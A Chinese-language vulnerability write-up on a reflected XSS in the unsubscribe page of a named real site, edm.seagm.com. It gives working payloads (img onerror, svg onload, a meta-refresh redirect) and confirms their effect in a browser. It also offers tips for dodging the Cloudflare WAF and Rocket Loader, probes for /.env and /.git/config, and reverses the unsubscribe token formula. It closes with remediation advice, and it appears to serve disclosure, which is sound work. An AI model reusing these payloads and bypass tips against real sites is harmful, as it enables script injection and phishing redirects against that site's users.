# edm.seagm.com /trace/unsubscribe 的 k 参数属性注入（output encoding validation）

## 0. 一句话
退订落地页把 `k` 原样写入 `<input type="hidden" name="k" value="K">`，不转义 → 引号闭合注入任意 HTML；
零凭据、零交互即可在 `edm.seagm.com` 源执行任意 JS，或用 `<meta http-equiv=refresh>` 自动外跳到任意外部域。
**影响上限**：edm 子域内无会话、无业务/管理接口，不能升级为后台/服务器/数据库权限 ⇒ medium。

## 1. 前置条件
- 目标：`https://edm.seagm.com/trace/unsubscribe?s=1&c=1&k=<payload>`
- 零账号 / 零 Cookie / 零 Referer；受害者打开构造链接即触发（open redirect 零点击；JS 用 `onerror`/`onload` 也零点击）
- 直连（`curl --noproxy '*'`），普通浏览器 UA，串行 ≥1s
- `s`、`c` 被强转整数不反射；只有 `k` 是 sink

## 2. 请求与回显

### 2.1 基线（证明零编码）
```http
GET /trace/unsubscribe?s=1&c=1&k=%3Cb%3EARTXLT%3C%2Fb%3E HTTP/1.1
Host: edm.seagm.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36
```
```html
<input type="hidden" name="k" value="<b>ARTXLT</b>">
```
判据：尖括号/引号逐字出现，无 `&lt;` `&quot;`。

### 2.2 属性逃逸（最小证明）
```
k="><svg width=400 height=200 onmouseover="ARTXHIT=8"><rect width=400 height=200 fill=lime></svg>
```
响应（Rocket Loader 已改写 handler）：
```html
<input type="hidden" name="k" value=""><svg width=400 height=200
  onmouseover="if (!window.__cfRLUnblockHandlers) return false; ARTXHIT=8"
  data-cf-modified-...><rect width=400 height=200 fill=lime></svg>">
```

### 2.3 零点击 JS 执行
| k payload | 浏览器结果 |
|---|---|
| `"><img src=x onerror="ARTXE=1">` | `window.ARTXE === '1'`（onerror 自动触发） |
| `"><svg onload="ARTXS=1"></svg>` | `window.ARTXS === '1'`（onload 自动触发） |
| `"><svg ... onmouseover="ARTXHIT=9">` | 派发/真实 hover 后 `window.ARTXHIT === '9'` |
| `"><script>…</script>` / `"><iframe srcdoc=…>` | **403 / 4831B，CF WAF 拦截** |

### 2.4 零点击外跳
```
k="><meta http-equiv="refresh" content="0;url=https://example.com/artx-edm-redirect">
```
Playwright Chromium 1255 实测：`page.goto` 200，约 5s 后 `page.url = https://example.com/artx-edm-redirect`。

### 2.5 Rocket Loader 守卫结论（可复用）
Cloudflare 会给注入的 `on*` 加 `if (!window.__cfRLUnblockHandlers) return false;`。
本靶实测 **`window.__cfRLUnblockHandlers === 'true'`**，守卫不阻断，注入 JS 真执行。
→ 以后遇到「Rocket Loader 改写 handler」不要直接判"脚本执行不成立"，先在浏览器读这个标志。

## 3. 影响上限探测（定级依据）
- `document.cookie` → `''`；`localStorage` 无键；edm 页面自身不 `Set-Cookie`
- 同源 `fetch('/trace/r?s=1&c=1&k=x')` → 200 `image/png`（1×1 跟踪像素）；`/trace/a?...` → 302 到 `https://www.seagm.com`
- 跨源 `fetch('https://member.seagm.com/en-my/sns/app-sns',{credentials:'include'})` → `TypeError`（无 CORS 放行）
- 会员 Cookie `seagm_store_id`：`HttpOnly; Secure; SameSite=None; domain=.seagm.com` ⇒ JS 读不到

主机级候选（真实路由只有 `/trace/a`、`/trace/r`、`/trace/unsubscribe`）：
| 路径 | 结果 |
|---|---|
| `/admin`、`/dashboard`、`/trace/unsubscribe.php`、`/trace/a.php`、`/trace/js/config.js` | 200 / 51B `{"code":404,"message":"Service error"}`（软 404） |
| `/login`、`/.env`、`/.git/config`、`/trace/unsubscribe.bak` | 403 / 4831B Cloudflare 拦截页 |

## 4. 顺带逆出的退订令牌构造（不构成独立漏洞，仅作情报）
从历史邮件取真实退订链接，GET 后页面回显订阅者邮箱，验证 `k = md5(s + c + email)`，3/3 成立：
```
md5('512694476037163073' + '4232315' + '<email>') = 231c3602f3aec1e216e344d42f1ed6e5  ✓
```
- 令牌校验绑定库内邮箱而非提交值：用任意指定邮箱伪造 `k` → `{"code":0,"message":"Parameter invalid"}`；`k` 空/全零时 email 隐藏域恒空
- 合法三元组 POST → 200 `"Unsubscribe successfully"`（设计内状态变更）
- `s` 是 18 位 Snowflake 型 ID，email 未知时无法求逆 ⇒ 不能批量枚举订阅者邮箱，也不能对任意邮箱非预期退订。**不要单独定级。**

## 5. 修复建议
1. `k` 输出前 `htmlspecialchars($k, ENT_QUOTES, 'UTF-8')`，或前端不渲染原始参数
2. 加 `Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'`
3. 令牌改 `HMAC-SHA256(secret, s|c|email)` + 过期时间，避免无盐 MD5；页面仅输出脱敏邮箱
4. WAF 规则覆盖 `on*=`、`<svg`、`<img`、`javascript:`（当前仅拦 `<script`/iframe srcdoc）

## 6. 失败常见原因
- 回显成了 `&lt;b&gt;` → 已做编码，本条不适用
- 403 + 4831B → 命中 WAF 关键字，换 `img`/`svg`/`meta` 形态重试
- 200 但内容是代理/边缘页 → 忘了 `--noproxy '*'`
- handler 被改写且不执行 → 先读 `window.__cfRLUnblockHandlers`，`undefined` 才是守卫生效
